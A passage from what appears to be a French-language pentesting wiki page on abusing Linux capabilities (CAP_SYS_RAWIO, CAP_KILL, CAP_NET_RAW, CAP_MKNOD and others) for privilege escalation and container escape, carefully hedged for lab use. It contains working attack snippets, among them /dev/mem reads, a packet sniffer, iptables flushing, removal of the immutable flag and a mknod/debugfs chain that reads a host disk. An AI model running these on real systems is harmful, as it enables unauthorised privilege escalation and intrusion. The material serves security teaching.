[**CAP_SYS_RAWIO**](https://man7.org/linux/man-pages/man7/capabilities.7.html) fournit plusieurs opérations sensibles, notamment l’accès à `/dev/mem`, `/dev/kmem` ou `/proc/kcore`, la modification de `mmap_min_addr`, l’accès aux appels système `ioperm(2)` et `iopl(2)`, ainsi que diverses commandes de disque. Le `FIBMAP ioctl(2)` est également activé par cette capacité, ce qui a déjà posé problème par le [passé](http://lkml.iu.edu/hypermail/linux/kernel/9907.0/0132.html). D’après la page de manuel, cela permet également à son détenteur d’effectuer diverses opérations spécifiques à un périphérique sur d’autres périphériques.<sup>[[14]](#references)</sup>

Cela peut être utile pour une **élévation de privilèges** et une **évasion de Docker**.<sup>[[14]](#references)</sup>

La capacité seule n’expose pas d’interface utile. Une évasion de conteneur nécessite également un périphérique ou une ressource de l’hôte accessible, des autorisations sur le groupe de contrôle des périphériques et le système de fichiers, ainsi qu’une technique spécifique au matériel et au noyau. Les restrictions strictes sur `/dev/mem`, le verrouillage du noyau, la virtualisation, seccomp et les politiques LSM éliminent généralement les voies génériques. Vérifiez d’abord la capacité et son exposition :

```bash
capsh --print | grep cap_sys_rawio
ls -l /dev/mem /dev/port 2>/dev/null
find /sys/bus/pci/devices -maxdepth 2 -name 'resource*' -ls 2>/dev/null
```

Si `/dev/mem` est l’interface approuvée, un laboratoire jetable peut démontrer la divulgation de mémoire de nœud au-delà d’une frontière en lisant et en hachant une plage sélectionnée à partir de la cartographie matérielle de ce laboratoire :

```bash
approved_physical_address=<lab-provided-decimal-address>
approved_byte_count=<lab-provided-size>
dd if=/dev/mem of=/tmp/ht-rawio-proof.bin bs=1 \
  skip="${approved_physical_address}" count="${approved_byte_count}" status=none
wc -c /tmp/ht-rawio-proof.bin
sha256sum /tmp/ht-rawio-proof.bin
rm /tmp/ht-rawio-proof.bin
```

Ne devinez pas la plage : la lecture de certaines régions MMIO peut avoir des effets secondaires, et une adresse valide sur une plateforme peut contrôler le matériel ou la mémoire du noyau sur une autre. La modification de la mémoire du noyau ou le contrôle d’un périphérique nécessitent une preuve approuvée et propre à la plateforme ; il n’existe pas d’exemple universel sûr d’écriture brute.

## CAP_KILL

**Cette capacité contourne les vérifications d’autorisation pour l’envoi de signaux aux processus dans les cas définis par le noyau**.<sup>[[14]](#references)</sup>

**Exemple avec un binaire**

Supposons que le binaire **`python`** dispose de cette capacité. Si vous pouviez **également modifier la configuration d’un service ou d’une socket** (ou tout fichier de configuration lié à un service), vous pourriez y installer une porte dérobée, puis tuer le processus associé à ce service et attendre que le nouveau fichier de configuration soit exécuté avec votre porte dérobée.

```python
#Use this python code to kill arbitrary processes
import os
import signal
pgid = os.getpgid(341)
os.killpg(pgid, signal.SIGKILL)
```

**Élévation de privilèges avec kill**

Si vous disposez de la capacité kill et qu’un **programme Node s’exécute en tant que root** (ou sous un autre utilisateur), vous pourriez probablement lui **envoyer** le **signal SIGUSR1** afin de **lui faire ouvrir le débogueur Node** , auquel vous pourriez vous connecter.

```bash
kill -s SIGUSR1 <nodejs-ps>
# After an URL to access the debugger will appear. e.g. ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d
```


{{#ref}}
../software-information/electron-cef-chromium-debugger-abuse.md
{{#endref}}


## CAP_NET_BIND_SERVICE

**Cette capacité permet de se lier aux ports Internet inférieurs à 1024.** Elle n’accorde pas directement des privilèges plus étendus.<sup>[[14]](#references)</sup>

**Exemple avec un binaire**

Si **`python`** dispose de cette capacité, il pourra écouter sur n’importe quel port et même s’y connecter depuis n’importe quel autre port (certains services exigent que les connexions proviennent de ports privilégiés spécifiques).

{{#tabs}}
{{#tab name="Listen"}}

```python
import socket
s=socket.socket()
s.bind(('0.0.0.0', 80))
s.listen(1)
conn, addr = s.accept()
while True:
        output = connection.recv(1024).strip();
        print(output)
```

{{#endtab}}

{{#tab name="Connect"}}

```python
import socket
s=socket.socket()
s.bind(('0.0.0.0',500))
s.connect(('10.10.10.10',500))
```

{{#endtab}}
{{#endtabs}}

## CAP_NET_RAW

[**CAP_NET_RAW**](https://man7.org/linux/man-pages/man7/capabilities.7.html) permet aux processus de **créer des sockets RAW et PACKET**, ce qui leur permet de générer et d’envoyer des paquets réseau arbitraires. Cela peut entraîner des risques de sécurité dans les environnements conteneurisés, notamment l’usurpation de paquets, l’injection de trafic et le contournement des contrôles d’accès réseau. Des acteurs malveillants pourraient exploiter cette capacité pour perturber le routage des conteneurs ou compromettre la sécurité du réseau hôte, surtout en l’absence de protections adéquates par pare-feu. En outre, **CAP_NET_RAW** permet des opérations comme le ping au moyen de requêtes ICMP RAW.<sup>[[14]](#references)</sup>

**Cela peut permettre la capture de paquets avec une interface de socket appropriée.** Cela n’accorde pas directement des privilèges plus étendus.<sup>[[14]](#references)</sup>

Pour établir une voie d’exposition d’identifiants, vérifiez également que le compte actuel peut exécuter un outil de capture doté de capacités effectives, que le trafic concerné traverse une interface visible dans son espace de noms réseau et que les données d’authentification sont envoyées en clair. Par exemple, des identifiants HTTP Basic transmis en HTTP non chiffré peuvent être observés sur l’interface loopback si l’outil de capture peut y accéder. Le passage à un autre compte nécessite également que l’identifiant capturé fonctionne pour une autre identité ; une capacité de fichier ou une requête de connexion visible ne suffit pas à établir la réutilisation du mot de passe.

Sur un hôte sans fil, la présence d’un outil d’audit WPS exécutable tel que `reaver` avec la capacité effective `CAP_NET_RAW`, ainsi que d’un point d’accès et d’une interface en mode moniteur visibles via `iw dev`, constitue un autre indice à examiner. Cela ne constitue **pas** une preuve d’une élévation de privilèges exploitable : le point d’accès doit permettre l’authentification par code PIN WPS sans verrouillage effectif, être accessible depuis l’interface sans fil et révéler une clé prépartagée (PSK) ; les privilèges de l’hôte ne changent que si cette PSK est réutilisée pour un compte. L’énumération passive doit signaler les modes et capacités des interfaces, sans envoyer de sondes ni essayer de codes PIN. Consultez [CERT/CC VU#723755](https://www.kb.cert.org/vuls/id/723755) pour connaître la faiblesse des codes PIN WPS et [la documentation du projet Reaver](https://github.com/shift/reaver-wps) pour le comportement de l’outil.

**Exemple avec un binaire**

Si le binaire **`tcpdump`** possède cette capacité, vous pourrez l’utiliser pour capturer des informations réseau.

```bash
getcap -r / 2>/dev/null
/usr/sbin/tcpdump = cap_net_raw+ep
```

Si l’**environnement** accorde cette capacité, **`tcpdump`** peut également l’utiliser pour espionner le trafic.<sup>[[14]](#references)</sup>

**Exemple avec un binaire 2**

L’exemple suivant est du code **`python2`** qui peut être utile pour intercepter le trafic de l’interface « **lo** » (**hôte local**). Le code provient du labo « _Les bases : CAP-NET_BIND + NET_RAW_ » de [https://attackdefense.pentesteracademy.com/](https://attackdefense.pentesteracademy.com).<sup>[[1]](#references)</sup>

```python
import socket
import struct

flags=["NS","CWR","ECE","URG","ACK","PSH","RST","SYN","FIN"]

def getFlag(flag_value):
    flag=""
    for i in xrange(8,-1,-1):
        if( flag_value & 1 <<i ):
            flag= flag + flags[8-i] + ","
    return flag[:-1]

s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(3))
s.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, 2**30)
s.bind(("lo",0x0003))

flag=""
count=0
while True:
    frame=s.recv(4096)
    ip_header=struct.unpack("!BBHHHBBH4s4s",frame[14:34])
    proto=ip_header[6]
    ip_header_size = (ip_header[0] & 0b1111) * 4
    if(proto==6):
        protocol="TCP"
        tcp_header_packed = frame[ 14 + ip_header_size : 34 + ip_header_size]
        tcp_header = struct.unpack("!HHLLHHHH", tcp_header_packed)
        dst_port=tcp_header[0]
        src_port=tcp_header[1]
        flag=" FLAGS: "+getFlag(tcp_header[4])

    elif(proto==17):
        protocol="UDP"
        udp_header_packed_ports = frame[ 14 + ip_header_size : 18 + ip_header_size]
        udp_header_ports=struct.unpack("!HH",udp_header_packed_ports)
        dst_port=udp_header[0]
        src_port=udp_header[1]

    if (proto == 17 or proto == 6):
        print("Packet: " + str(count) + " Protocol: " + protocol + " Destination Port: " + str(dst_port) + " Source Port: " + str(src_port) + flag)
        count=count+1
```

## CAP_NET_ADMIN + CAP_NET_RAW

[**CAP_NET_ADMIN**](https://man7.org/linux/man-pages/man7/capabilities.7.html) confère à son détenteur le pouvoir de **modifier la configuration réseau**, notamment les paramètres du pare-feu, les tables de routage, les permissions des sockets et les paramètres des interfaces réseau dans l’espace de noms réseau actuel. Elle peut également permettre d’activer le mode promiscuité sur une interface de cet espace de noms ; cela peut exposer le trafic acheminé vers cette interface, mais ne permet pas à lui seul d’espionner des interfaces arbitraires dans d’autres espaces de noms réseau.<sup>[[14]](#references)</sup>

Ces opérations affectent l’**espace de noms réseau actuel** du processus. Le contrôle de l’état réseau de l’hôte nécessite `--network=host`, `hostNetwork: true` dans Kubernetes, ou un mécanisme distinct d’entrée dans un espace de noms. `CAP_NET_RAW` seul ne fournit pas un shell générique sur l’hôte, mais a participé à une évasion documentée et spécifique à un protocole, spécifique à un protocole : une chaîne d’attaque historique sur GCE combinait root, l’espace de noms réseau de l’hôte, `CAP_NET_ADMIN`, `CAP_NET_RAW`, du trafic de métadonnées en clair et une requête adressée à l’agent invité, exploitable par une condition de concurrence, pour injecter une clé SSH. Consultez [GCP - Évasion de Docker via le réseau](https://cloud.hacktricks.wiki/en/pentesting-cloud/gcp-security/gcp-privilege-escalation/gcp-network-docker-escape.html) pour connaître les prérequis complets et les réserves concernant les métadonnées modernes servies en HTTPS.

**Exemple avec un binaire**

Supposons que le **binaire Python** possède ces capacités.

```python
#Dump iptables filter table rules
import iptc
import pprint
json=iptc.easy.dump_table('filter',ipv6=False)
pprint.pprint(json)

#Flush iptables filter table
import iptc
iptc.easy.flush_table('filter')
```

## CAP_LINUX_IMMUTABLE

**Cette capacité permet de modifier les indicateurs d’inode, tels que « immuable » et « ajout seulement ».** Elle ne confère pas directement de privilèges d’escalade plus étendus.<sup>[[14]](#references)</sup>

**Exemple avec un binaire**

Si vous constatez qu’un fichier est immuable et que Python possède cette capacité, vous pouvez **supprimer l’attribut immuable pour rendre le fichier modifiable :**

```python
#Check that the file is imutable
lsattr file.sh
----i---------e--- backup.sh
```

```python
# Python code to remove the immutable flag and allow modifications
import fcntl
import os
import struct

FS_IMMUTABLE_FL = 0x00000010
FS_IOC_GETFLAGS = 0x80086601
FS_IOC_SETFLAGS = 0x40086602

fd = os.open('/path/to/file.sh', os.O_RDONLY)
flags = struct.unpack('i', fcntl.ioctl(fd, FS_IOC_GETFLAGS, struct.pack('i', 0)))[0]
fcntl.ioctl(fd, FS_IOC_SETFLAGS, struct.pack('i', flags & ~FS_IMMUTABLE_FL))
os.close(fd)

with open('/path/to/file.sh', 'a') as f:
    f.write('New content for the file\n')
```

Les opérations `FS_IOC_GETFLAGS` et `FS_IOC_SETFLAGS` lisent et modifient les indicateurs d’inode ; `FS_IMMUTABLE_FL` est l’indicateur d’immuabilité supprimé dans cet exemple.<sup>[[27]](#references)</sup>

> [!TIP]
> Notez que, généralement, cet attribut immuable est défini et supprimé à l’aide de :
>
> ```bash
> sudo chattr +i file.txt
> sudo chattr -i file.txt
> ```

## CAP_SYS_CHROOT

[**CAP_SYS_CHROOT**](https://man7.org/linux/man-pages/man7/capabilities.7.html) permet d’exécuter l’appel système `chroot(2)`, qui peut permettre de s’échapper d’un environnement `chroot(2)` mal configuré à l’aide de techniques connues.<sup>[[11]](#references)[[14]](#references)</sup>

Il s’agit d’une **capacité permettant de s’échapper d’un environnement chroot, et non de s’évader directement d’un conteneur vers l’hôte**. Elle n’expose pas le système de fichiers de l’hôte et ne contourne pas ses permissions. Si la racine de l’hôte est déjà montée ou accessible via `/proc/<pid>/root`, `chroot()` définit simplement cette arborescence existante comme racine des chemins du processus. Par ailleurs, la modification des espaces de noms de montage avec `setns(2)` nécessite à la fois `CAP_SYS_CHROOT` et `CAP_SYS_ADMIN` dans l’espace de noms utilisateur de l’appelant, ainsi que `CAP_SYS_ADMIN` dans l’espace de noms utilisateur propriétaire de l’espace de noms de montage cible.<sup>[[14]](#references)</sup>

- [Comment s’échapper de différentes solutions chroot](https://deepsec.net/docs/Slides/2015/Chw00t_How_To_Break%20Out_from_Various_Chroot_Solutions_-_Bucsay_Balazs.pdf).<sup>[[11]](#references)</sup>
- [chw00t : outil d’évasion de chroot](https://github.com/earthquake/chw00t/)

## CAP_SYS_BOOT

[**CAP_SYS_BOOT**](https://man7.org/linux/man-pages/man7/capabilities.7.html) permet d’exécuter l’appel système `reboot(2)` pour redémarrer le système, notamment avec des commandes telles que `LINUX_REBOOT_CMD_RESTART2` ; elle permet également d’utiliser `kexec_load(2)` et, depuis Linux 3.17, `kexec_file_load(2)` pour charger respectivement de nouveaux noyaux de secours ou des noyaux de secours signés.<sup>[[14]](#references)</sup>

Dans un espace de noms PID privé, une demande `reboot()` prise en charge met fin au processus init de cet espace de noms au lieu de redémarrer l’hôte. L’impact d’un redémarrage de l’hôte nécessite donc l’espace de noms PID initial, généralement en partageant les PID de l’hôte. Une prise de contrôle via kexec nécessite également une image compatible, un appel système disponible et une politique de verrouillage et de signature permissive. Ne déclenchez aucune de ces opérations sur un hôte partagé dans le seul but de vérifier cette capacité :

```bash
capsh --print | grep cap_sys_boot
readlink /proc/self/ns/pid /proc/1/ns/pid
command -v kexec 2>/dev/null
cat /sys/kernel/security/lockdown 2>/dev/null
```

## CAP_SYSLOG

[**CAP_SYSLOG**](https://man7.org/linux/man-pages/man7/capabilities.7.html) a été séparée de la capacité plus générale **CAP_SYS_ADMIN** sous Linux 2.6.37, afin d’accorder spécifiquement la possibilité d’utiliser l’appel `syslog(2)`. Cette capacité permet de consulter les adresses du noyau via `/proc` et des interfaces similaires lorsque le paramètre `kptr_restrict` vaut 1, ce paramètre contrôlant l’exposition des adresses du noyau. Depuis Linux 2.6.39, la valeur par défaut de `kptr_restrict` est 0, ce qui signifie que les adresses du noyau sont exposées, bien que de nombreuses distributions règlent ce paramètre sur 1 (masquer les adresses sauf pour l’UID 0) ou 2 (toujours masquer les adresses) pour des raisons de sécurité.<sup>[[14]](#references)</sup>

En outre, **CAP_SYSLOG** permet d’accéder à la sortie de `dmesg` lorsque `dmesg_restrict` vaut 1. Malgré ces changements, **CAP_SYS_ADMIN** conserve la possibilité d’effectuer des opérations `syslog`, en raison de précédents historiques.<sup>[[14]](#references)</sup>

## CAP_MKNOD

[**CAP_MKNOD**](https://man7.org/linux/man-pages/man7/capabilities.7.html) étend les possibilités de l’appel système `mknod` au-delà de la création de fichiers ordinaires, de FIFO (tubes nommés) ou de sockets de domaine UNIX. Elle permet spécifiquement de créer des fichiers spéciaux, notamment :<sup>[[14]](#references)</sup>

- **S_IFCHR** : fichiers spéciaux de type caractère, tels que les terminaux.
- **S_IFBLK** : fichiers spéciaux de type bloc, tels que les disques.

Cette capacité est utile aux processus qui doivent créer des fichiers de périphérique, notamment des périphériques caractères ou blocs.<sup>[[14]](#references)</sup>

Elle figure dans l’ensemble de capacités par défaut documenté de Docker ; vérifiez la configuration réelle de l’environnement d’exécution au lieu de supposer que tous les déploiements utilisent les mêmes valeurs par défaut ([liste des capacités par défaut de Moby](https://github.com/moby/moby/blob/master/oci/caps/defaults.go#L6-L19)).<sup>[[19]](#references)</sup>

Pour s’évader d’un conteneur, `CAP_MKNOD` peut créer un point d’accès manquant vers un véritable périphérique de l’hôte, mais elle ne **crée pas** le périphérique sous-jacent et ne **contourne pas** le groupe de contrôle des périphériques. La chaîne complète nécessite :

1. La capacité `CAP_MKNOD` effective dans l’espace de noms utilisateur initial, car la création de périphériques n’est pas isolée par espace de noms.
2. Le type de bloc ou de caractère, ainsi que les numéros majeur et mineur, doivent correspondre à un véritable périphérique hôte.
3. Autorisation du groupe de contrôle des périphériques d’ouvrir ce périphérique.
4. Un lecteur compatible avec le système de fichiers, ou `CAP_SYS_ADMIN` pour monter un système de fichiers de type bloc.
5. Autorisations du système de fichiers et du LSM permettant de créer et d’utiliser le nœud.

Pour un périphérique bloc de laboratoire de la famille ext dont les numéros majeur et mineur réels sont `252:1`, une validation en lecture seule s’effectue ainsi :

```bash
mknod /dev/ht-node-root b 252 1
ls -l /dev/ht-node-root
debugfs -R 'cat /etc/hostname' /dev/ht-node-root
rm /dev/ht-node-root
```

Remplacez les numéros par ceux indiqués par `/sys/class/block/<device>/dev`. Si la création du nœud réussit, mais que son ouverture renvoie `Operation not permitted`, le groupe de contrôle des périphériques bloque toujours l’accès. C’est le résultat normal dans un conteneur qui dispose simplement de la valeur par défaut Docker, `CAP_MKNOD`, sans autorisation explicite pour le périphérique.

Il existe également une technique distincte d’**élévation locale de privilèges reposant sur deux points d’appui** , qu’il ne faut pas confondre avec l’accès direct au périphérique du conteneur. Un processus root dans un conteneur partageant l’espace de noms utilisateur initial peut créer un nœud de périphérique bloc, tandis qu’un shell non privilégié sur l’hôte, avec un UID correspondant, ouvre ce nœud via `/proc/<container-pid>/root`. L’ouverture est alors évaluée dans le groupe de contrôle du shell de l’hôte ; le refus du groupe de contrôle des périphériques du conteneur ne protège donc plus le périphérique.<sup>[[7]](#references)</sup>

Dans le conteneur, créez le nœud et laissez tourner un processus ayant l’UID du point d’appui déjà présent sur l’hôte :

```bash
host_uid=1000 # Replace with the UID of the existing unprivileged host shell.
mknod /dev/ht-node-root b 252 1 # Replace with the real host device numbers.
chown "$host_uid" /dev/ht-node-root
chmod 600 /dev/ht-node-root
bridge_user=$(getent passwd "$host_uid" | cut -d: -f1)
if [ -z "$bridge_user" ]; then
  useradd -u "$host_uid" -M htbridge
  bridge_user=htbridge
fi
su -s /bin/sh "$bridge_user" -c 'sleep 600'
```

Depuis le shell existant sur l’hôte avec cet UID, identifiez le PID hôte du processus du conteneur en attente et utilisez sa racine procfs comme chemin vers le périphérique :

```bash
container_pid=<host-pid-of-the-matching-uid-process>
stat "/proc/${container_pid}/root/dev/ht-node-root"
debugfs -R 'cat /etc/hostname' "/proc/${container_pid}/root/dev/ht-node-root"
```

Cette chaîne nécessite les deux points d’appui, un espace de noms utilisateur à correspondance d’identités ou partagé, l’autorisation de parcourir le `/proc/<pid>/root` ciblé, un véritable périphérique avec les numéros majeur et mineur corrects, ainsi qu’un groupe de contrôle externe qui autorise l’ouverture. `hidepid`, les règles d’accès ptrace, un LSM, une incompatibilité du système de fichiers ou le remappage de l’espace de noms utilisateur peuvent la faire échouer. L’intérêt de cette technique historique est précisément d’expliquer comment `/proc/<pid>/root` peut contourner la restriction du groupe de contrôle des périphériques du *conteneur* ; elle ne prétend pas que `CAP_MKNOD` suffit à s’échapper d’un conteneur normalement isolé.<sup>[[7]](#references)</sup>

### CAP_SETPCAP

Sur les noyaux Linux actuels prenant en charge les capacités de fichier, **`CAP_SETPCAP`** permet à un thread d’ajouter à son ensemble héritable des capacités de son ensemble de bornage, d’abandonner des capacités de son ensemble de bornage et de modifier ses bits de sécurité. Elle ne permet pas à un processus d’accorder arbitrairement des capacités à un autre processus ; ce comportement ne s’applique qu’aux noyaux antérieurs à la version 2.6.25, dépourvus de la prise en charge des capacités de fichier.<sup>[[14]](#references)</sup>

L’appel système `capset()` peut modifier les ensembles effectif, autorisé et héritable d’un thread, mais le nouvel ensemble autorisé ne peut pas contenir de capacités absentes de l’ensemble autorisé existant, et les mises à jour de l’ensemble héritable restent soumises aux contraintes du noyau.<sup>[[14]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [AttackDefense (Pentester Academy) - Laboratoires d’élévation de privilèges avec les capacités Linux](https://attackdefense.pentesteracademy.com)
- [2] [Grimoire du hacker - Élévation de privilèges sous Linux](https://vulp3cula.gitbook.io/hackers-grimoire/post-exploitation/privesc-linux)
- [3] [Notions de base sur les conteneurs Linux : capacités](https://www.schutzwerk.com/en/43/posts/linux_container_capabilities/)
- [4] [Les capacités Linux : les bases](https://linux-audit.com/linux-capabilities-101/)
- [5] [Tirer parti des capacités Linux](https://www.linuxjournal.com/article/5737)
- [6] [Capacités excessives](https://0xn3va.gitbook.io/cheat-sheets/container/escaping/excessive-capabilities#cap_sys_module)
- [7] [Abus de l’accès aux espaces de noms de montage via /proc/pid/root](https://labs.reversec.com/posts/2020/06/abusing-access-to-mount-namespaces-through-procpidroot)
- [8] [Capacités Linux : pourquoi elles existent et comment elles fonctionnent](https://blog.container-solutions.com/linux-capabilities-why-they-exist-and-how-they-work)
- [9] [Comprendre les capacités sous Linux](https://blog.ploetzli.ch/2014/understanding-linux-capabilities/)
- [10] [PoC pour contourner seccomp si ptrace est autorisé](https://gist.github.com/thejh/8346f47e359adecd1d53)
- [11] [Comment s’échapper des différentes solutions chroot](https://deepsec.net/docs/Slides/2015/Chw00t_How_To_Break%20Out_from_Various_Chroot_Solutions_-_Bucsay_Balazs.pdf)
- [12] [shocker.c - exploit original d’évasion de Docker CAP_DAC_READ_SEARCH par Sebastian Krahmer](http://stealth.openwall.net/xSports/shocker.c)
- [13] [Docker breakout exploit analysis](https://medium.com/@fun_cuddles/docker-breakout-exploit-analysis-a274fff0e6b3)
- [14] [capabilities(7) - page de manuel Linux](https://man7.org/linux/man-pages/man7/capabilities.7.html)
- [15] [proc_pid_status(5) - page de manuel Linux](https://man7.org/linux/man-pages/man5/proc_pid_status.5.html)
- [16] [pam_cap(8) - page de manuel Linux](https://man7.org/linux/man-pages/man8/pam_cap.8.html)
- [17] [capability.conf(5) - page de manuel Ubuntu](https://manpages.ubuntu.com/manpages/bionic/man5/capability.conf.5.html)
- [18] [systemd.exec(5) - page de manuel Linux](https://man7.org/linux/man-pages/man5/systemd.exec.5.html)
- [19] [Exécution de conteneurs - Documentation Docker](https://docs.docker.com/engine/containers/run/)
- [20] [docker container run - Docker Docs](https://docs.docker.com/reference/cli/docker/container/run)
- [21] [cap_text_formats(7) - page de manuel Linux](https://man7.org/linux/man-pages/man7/cap_text_formats.7.html)
- [22] [getpcaps(8) - page de manuel Linux](https://man7.org/linux/man-pages/man8/getpcaps.8.html)
- [23] [getcap(8) - page de manuel Linux](https://man7.org/linux/man-pages/man8/getcap.8.html)
- [24] [amicontained](https://github.com/genuinetools/amicontained)
- [25] [setcap(8) - page de manuel Linux](https://man7.org/linux/man-pages/man8/setcap.8.html)
- [26] [capsh(1) - page de manuel Linux](https://man7.org/linux/man-pages/man1/capsh.1.html)
- [27] [ioctl_iflags(2) - page de manuel Linux](https://man7.org/linux/man-pages/man2/ioctl_iflags.2.html)

{{#include ../../banners/hacktricks-training.md}}
